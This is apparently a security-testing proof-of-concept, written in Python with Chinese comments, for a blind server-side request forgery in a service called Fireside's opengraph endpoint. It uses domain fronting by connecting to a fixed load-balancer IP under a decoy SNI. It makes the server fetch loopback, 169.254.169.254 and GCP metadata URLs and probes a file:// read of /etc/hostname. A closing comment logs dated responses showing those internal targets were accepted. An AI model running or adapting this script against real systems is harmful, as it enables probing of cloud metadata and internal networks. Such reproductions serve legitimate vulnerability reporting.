#!/usr/bin/env python3
# Fireside POST /api/opengraph-objects —— 服务端 URL 取回（盲 SSRF）复现脚本
# 依赖：python3 标准库（http.client + ssl + socket），无第三方包
# 用法：
#   1) 把 APP_TOKEN 换成任意账号自签的 fireside app-scoped Bearer
#   2) python3 fireside_opengraph_ssrf.py
#   3) 结果同时打印并追加到 ./opengraph_probe_log.jsonl
#
# 说明：本脚本只做只读的元数据解析请求（会创建 opengraph 对象但不含任何业务写操作）。
# 注意：老版本材料里出现的 "soucommand execution validation_url" 是清洗污染，
#       真实 JSON 字段名是 source_url。

import base64, json, socket, ssl, sys, time, http.client

# --- 域前置参数（实测值，复现时按当日 DNS 重新解析 LB IP） ---
IP_BE  = "34.149.132.97"                                        # backend.fireside-*.piappengine.com 所在 GCP LB
SNI    = "example.com"                                          # 关键：前置域名，不能填真实 host
HOST   = "backend.fireside-ajr8henb8rb82w4u.piappengine.com"
CTX    = ssl._create_unverified_context()
APP_TOKEN = "<fireside app-scoped token>"                        # 见 usage：consent_sharing 自签

LOG = "opengraph_probe_log.jsonl"


def req(method, path, body=None, token=APP_TOKEN, timeout=40):
    h = {"User-Agent": "Mozilla/5.0", "Accept": "application/json", "Host": HOST}
    if token:
        h["Authorization"] = "Bearer " + token
    if body is not None:
        h["Content-Type"] = "application/json"
        body = json.dumps(body)
    sock = socket.create_connection((IP_BE, 443), timeout=timeout)
    ss = CTX.wrap_socket(sock, server_hostname=SNI)
    conn = http.client.HTTPConnection(IP_BE, 443, timeout=timeout)
    conn.sock = ss
    try:
        t0 = time.time()
        conn.request(method, path, body=body, headers=h)
        r = conn.getresponse()
        data = r.read().decode("utf-8", "replace")
        return r.status, data, round(time.time() - t0, 3)
    finally:
        try:
            conn.close()
        except Exception:
            pass


def post_og(url, note):
    st, bd, cost = req("POST", "/api/opengraph-objects", {"source_url": url})
    print("\n== %s ==" % note)
    print("source_url =", url)
    print("HTTP %s  (%.3fs)" % (st, cost))
    print(bd[:1200])
    with open(LOG, "a", encoding="utf-8") as f:
        f.write(json.dumps({"note": note, "source_url": url, "status": st,
                            "elapsed": cost, "body": bd}, ensure_ascii=False) + "\n")
    return st, bd


def main():
    # 0) 身份回读：证明调用者是普通账号（无审核/管理角色）
    st, bd, _ = req("GET", "/api/users/me")
    print("[0] GET /api/users/me ->", st, bd[:400])
    if st == 200:
        try:
            me = json.loads(bd)
            print("    roles=", me.get("roles"),
                  "moderation_level=", (me.get("moderation_data") or {}).get("moderation_level"))
        except Exception:
            pass

    # 1) 阳性对照：证明该路由真的在服务端取回并解析 og 元数据
    post_og("https://example.com/", "baseline: real og fetch (expect title=Example Domain)")

    # 2) 内网 / 链路本地 / 云元数据（expect 200 approved=true, resolved_url=内网地址）
    post_og("http://127.0.0.1/", "loopback")
    post_og("http://169.254.169.254/latest/meta-data/", "AWS/GCP link-local metadata")
    post_og("http://metadata.google.internal/computeMetadata/v1/", "GCP metadata hostname")

    # 3) 对照：证明取回代码真实执行 / 方案白名单存在
    post_og("http://localhost/", "control: DNS resolve then connect (expect 500, differs from 127.0.0.1 200)")
    post_og("file:///etc/hostname", "control: scheme whitelist (expect 422 invalid_url)")

    print("""
判据（缺一不算）：
  · baseline 200 且 title/description 为远端页面真实内容  -> 服务端取回 + og 解析成立
  · 127.0.0.1 / 169.254.169.254 / metadata.google.internal 全部 200 approved=true
    且响应里 resolved_url 就是提交的内网地址              -> 无私网地址黑名单（盲 SSRF 原语成立）
  · localhost 500 vs 127.0.0.1 200                          -> 取回代码真实执行，非纯校验
  · file:// -> 422 invalid_url                              -> 只有方案白名单
边界：三条内网目标均未回显 og 字段（title 回退为 URL / description 为空），
      未取到云元数据 token 或任何内网内容，属盲 SSRF，勿夸大成数据外带。
""")

    # 备注：GET /api/opengraph-objects/{id} 实测为 404（单条读路由不存在），
    #       创建侧结果只以创建响应体为准。


if __name__ == "__main__":
    main()

# ---------------------------------------------------------------------------
# 实测记录（2026-11-11，task#221 / finding#672，原始报文 /opt/artex/data/tasks/221/i30410/）
#   域前置：TCP 34.149.132.97:443 / SNI example.com / Host backend.fireside-ajr8henb8rb82w4u.piappengine.com
#   令牌：普通账号 fireside app-scoped Bearer（GET /api/users/me 200, roles:[], moderation_level:0）
#
#   [baseline] {"source_url":"https://example.com/"}
#     -> 200 {"source_url":"https://example.com/","resolved_url":"https://example.com/",
#             "resolved_domain":"example.com","approved":true,
#             "title":"Example Domain",
#             "description":"This domain is for use in documentation examples..."}
#   [loopback] {"source_url":"http://127.0.0.1/"}
#     -> 200 {"id":"6aec9b8db602a4369b24535d","source_url":"http://127.0.0.1/",
#             "resolved_url":"http://127.0.0.1/","resolved_domain":"0.1",
#             "approved":true,"title":"http://127.0.0.1/"}
#   [linklocal] {"source_url":"http://169.254.169.254/latest/meta-data/"}
#     -> 200 {"id":"6a70a76665c778dd69c1950b","resolved_url":"http://169.254.169.254/latest/meta-data/",
#             "resolved_domain":"169.254","approved":true,"description":""}
#   [gcp] {"source_url":"http://metadata.google.internal/computeMetadata/v1/"}
#     -> 200 {"id":"6a70a76718abde7be656d8bf","resolved_domain":"google.internal",
#             "approved":true,"description":""}
#   [control] {"source_url":"http://localhost/"}
#     -> 500 {"error":"An unexpected error occurred. Please try again later."}
#   [control] {"source_url":"file:///etc/hostname"}
#     -> 422 {"error_type":"invalid_url"}
#   [readback] GET /api/opengraph-objects/<id> -> 404（单条读路由不存在）
#
# 影响边界：可让服务端向任意 http(s) 内网/链路本地/云元数据地址发起请求，
#   并以 200(approved=true) / 500 的差异区分服务端行为；未取得内网响应内容，勿报数据外带。
